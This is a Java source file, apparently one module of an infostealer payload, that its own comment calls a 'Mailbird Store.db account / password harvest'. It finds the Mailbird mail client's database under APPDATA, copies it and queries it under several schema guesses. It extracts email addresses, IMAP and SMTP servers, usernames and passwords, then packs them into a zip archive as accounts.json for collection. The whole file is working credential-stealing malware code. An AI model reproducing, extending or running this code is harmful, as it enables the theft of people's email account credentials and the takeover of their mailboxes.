package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/** Mailbird Store.db account / password harvest. */
final class MailbirdEmailExport {

    private static final String LOG = "mailbird";

    private MailbirdEmailExport() {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    private record Account(
            String email,
            String name,
            String imapServer,
            String imapUser,
            String imapPassword,
            String smtpServer,
            String smtpUser,
            String smtpPassword,
            int imapPort,
            int smtpPort) {}

    static boolean exists() {
        return storeDb() != null;
    }

    private static Path storeDb() {
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return null;
        }
        Path p = Path.of(appData, "Mailbird", "Store", "Store.db");
        return Files.isRegularFile(p) ? p : null;
    }

    static ZipResult collect(Path outZip) {
        Path db = storeDb();
        if (db == null) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("mailbird", "Mailbird", false, 0, 0, "", "not found"));
        }
        List<Account> accounts = new ArrayList<>();
        Path tmp = null;
        try {
            Class.forName("org.sqlite.JDBC");
            tmp = Files.createTempFile("mailbird-store-", ".db");
            Files.copy(db, tmp, StandardCopyOption.REPLACE_EXISTING);
            try (Connection c = DriverManager.getConnection("jdbc:sqlite:" + tmp.toAbsolutePath());
                    Statement st = c.createStatement()) {
                // Schema varies by version — try several queries
                accounts.addAll(queryFlexible(st));
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "db: " + e.getMessage());
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "mailbird",
                            "Mailbird",
                            true,
                            0,
                            0,
                            db.toAbsolutePath().toString(),
                            e.getMessage()));
        } finally {
            if (tmp != null) {
                try {
                    Files.deleteIfExists(tmp);
                } catch (IOException ignored) {
                    /* ignore */
                }
            }
        }

        if (accounts.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "mailbird",
                            "Mailbird",
                            true,
                            0,
                            0,
                            db.toAbsolutePath().toString(),
                            "no accounts in Store.db"));
        }

        try {
            String json = buildJson(accounts);
            byte[] bytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "accounts.json", bytes);
            }
            DevLog.info(LOG, "accounts=" + accounts.size() + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "mailbird",
                            "Mailbird",
                            true,
                            accounts.size(),
                            bytes.length,
                            db.toAbsolutePath().toString(),
                            ""));
        } catch (Exception e) {
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "mailbird", "Mailbird", true, 0, 0, db.toString(), e.getMessage()));
        }
    }

    private static List<Account> queryFlexible(Statement st) {
        List<Account> out = new ArrayList<>();
        String[] sqls = {
            "SELECT Email, Name, IncomingServer, IncomingUsername, IncomingPassword, "
                    + "OutgoingServer, OutgoingUsername, OutgoingPassword, IncomingPort, OutgoingPort "
                    + "FROM Accounts",
            "SELECT Address AS Email, Name, Server AS IncomingServer, Username AS IncomingUsername, "
                    + "Password AS IncomingPassword, SmtpServer AS OutgoingServer, "
                    + "SmtpUsername AS OutgoingUsername, SmtpPassword AS OutgoingPassword, "
                    + "Port AS IncomingPort, SmtpPort AS OutgoingPort FROM Accounts",
            "SELECT * FROM Accounts"
        };
        for (String sql : sqls) {
            try (ResultSet rs = st.executeQuery(sql)) {
                while (rs.next()) {
                    Map<String, String> row = new LinkedHashMap<>();
                    var meta = rs.getMetaData();
                    for (int i = 1; i <= meta.getColumnCount(); i++) {
                        String col = meta.getColumnLabel(i);
                        Object v = rs.getObject(i);
                        row.put(col == null ? ("c" + i) : col, v == null ? "" : String.valueOf(v));
                    }
                    Account a = fromRow(row);
                    if (a != null) {
                        out.add(a);
                    }
                }
                if (!out.isEmpty()) {
                    return out;
                }
            } catch (Exception ignored) {
                /* try next schema */
            }
        }
        return out;
    }

    private static Account fromRow(Map<String, String> row) {
        String email = first(row, "Email", "Address", "email", "MailAddress");
        String name = first(row, "Name", "DisplayName", "name");
        String imapServer = first(row, "IncomingServer", "Server", "ImapServer", "Host");
        String imapUser = first(row, "IncomingUsername", "Username", "ImapUsername", "UserName");
        String imapPass = first(row, "IncomingPassword", "Password", "ImapPassword");
        String smtpServer = first(row, "OutgoingServer", "SmtpServer", "SMTPServer");
        String smtpUser = first(row, "OutgoingUsername", "SmtpUsername", "SMTPUsername");
        String smtpPass = first(row, "OutgoingPassword", "SmtpPassword", "SMTPPassword");
        int imapPort = parseInt(first(row, "IncomingPort", "Port", "ImapPort"));
        int smtpPort = parseInt(first(row, "OutgoingPort", "SmtpPort", "SMTPPort"));
        if (email.isBlank() && imapServer.isBlank() && smtpServer.isBlank()) {
            return null;
        }
        return new Account(
                email, name, imapServer, imapUser, imapPass, smtpServer, smtpUser, smtpPass, imapPort, smtpPort);
    }

    private static String first(Map<String, String> row, String... keys) {
        for (String k : keys) {
            for (Map.Entry<String, String> e : row.entrySet()) {
                if (e.getKey() != null && e.getKey().equalsIgnoreCase(k) && e.getValue() != null
                        && !e.getValue().isBlank()) {
                    return e.getValue().trim();
                }
            }
        }
        return "";
    }

    private static int parseInt(String s) {
        try {
            return Integer.parseInt(s.trim());
        } catch (Exception e) {
            return 0;
        }
    }

    private static String buildJson(List<Account> accounts) {
        StringBuilder sb = new StringBuilder(1024);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("count", accounts.size())).append(',');
        sb.append("\"accounts\":[");
        for (int i = 0; i < accounts.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Account a = accounts.get(i);
            sb.append('{');
            sb.append(Json.stringField("email", a.email())).append(',');
            sb.append(Json.stringField("name", a.name())).append(',');
            sb.append(Json.stringField("imapServer", a.imapServer())).append(',');
            sb.append(Json.stringField("imapUser", a.imapUser())).append(',');
            sb.append(Json.stringField("imapPassword", a.imapPassword())).append(',');
            sb.append(Json.intField("imapPort", a.imapPort())).append(',');
            sb.append(Json.stringField("smtpServer", a.smtpServer())).append(',');
            sb.append(Json.stringField("smtpUser", a.smtpUser())).append(',');
            sb.append(Json.stringField("smtpPassword", a.smtpPassword())).append(',');
            sb.append(Json.intField("smtpPort", a.smtpPort()));
            sb.append('}');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
